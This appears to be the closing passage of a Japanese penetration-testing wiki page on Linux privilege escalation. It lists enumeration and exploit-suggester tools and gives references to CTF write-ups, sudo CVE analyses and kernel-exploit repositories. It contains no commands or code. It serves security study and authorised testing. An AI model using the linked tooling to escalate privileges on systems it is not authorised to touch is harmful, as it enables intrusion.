**Enumy**：[https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**Unix Privesc Check：** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**Linux Priv Checker：** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot：** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop：** LinuxとMacのカーネル脆弱性を列挙 [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**Mestaploit：** _**multi/recon/local_exploit_suggester**_\
**Linux Exploit Suggester：** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail（物理アクセス）：** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**その他スクリプトのまとめ**：[https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [0xdf – HTB Planning（Crontab UI権限昇格、zip -Pの認証情報再利用）](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era：cronで実行されるモニター向けの偽造.text_sigペイロード](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – Holiday Hack Challenge 2025：Neighborhood Watch Bypass（sudo env_keep PATH ハイジャック）](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [Linuxの基本的な権限昇格](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [6] [Linux権限昇格ガイド](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [攻撃と防御：2016年のLinux権限昇格テクニック](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [コマンド実行は誰も予期しない!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo（LD_PRELOAD）（Linux権限昇格）](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – 演習ラボの解説 - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation：Linux権限昇格のヒントとテクニック](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i：Linux列挙と権限昇格ツール](https://github.com/rtcrowley/linux-private-i)
- [14] [ソケットとは？](https://www.linux.com/news/what-socket/)
- [15] [Peppo（Proving Grounds）の攻略記](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [D-BUSに乗り込め](https://www.linuxjournal.com/article/7744)
- [17] [SUID実行ファイルによるLinux権限昇格](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo 第2部 – Linux権限昇格](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [LinuxでACLを管理する方法](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [network-scripts経由でのRedhat/CentOSのroot権限取得](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [systemdとは？](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka（ログ経由のbash算術式インジェクション、全体の攻撃チェーン）](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [GNU Bashマニュアル – BASH_ENV（非対話型起動ファイル）](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – HTB Environment（sudo env_keep BASH_ENV → root）](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous（sudo terraform dev_overrides + TF_VARシンボリックリンクによる権限昇格）](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik（pg_basebackupのcronコピー → SUID bash）](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – 名付ければ、VMwareが昇格させる（CVE-2025-41244）](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463：Sudoのchrootによる権限昇格](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – CVE-2025-32462およびCVE-2025-32463：Sudoの権限昇格脆弱性](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB：Browsed](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – PYCリポジトリディレクトリ](https://peps.python.org/pep-3147/)
- [32] [Python importlibドキュメント](https://docs.python.org/3/library/importlib.html)
- [33] [polkit/polkit の問題 #74](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/security-research](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [@paragonsecによるツイート](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com - Linuxでのパスワード記録](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at - logrotateの競合状態の詳細](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Python 3.10ドキュメント – `site`とパス設定ファイル](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB：SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
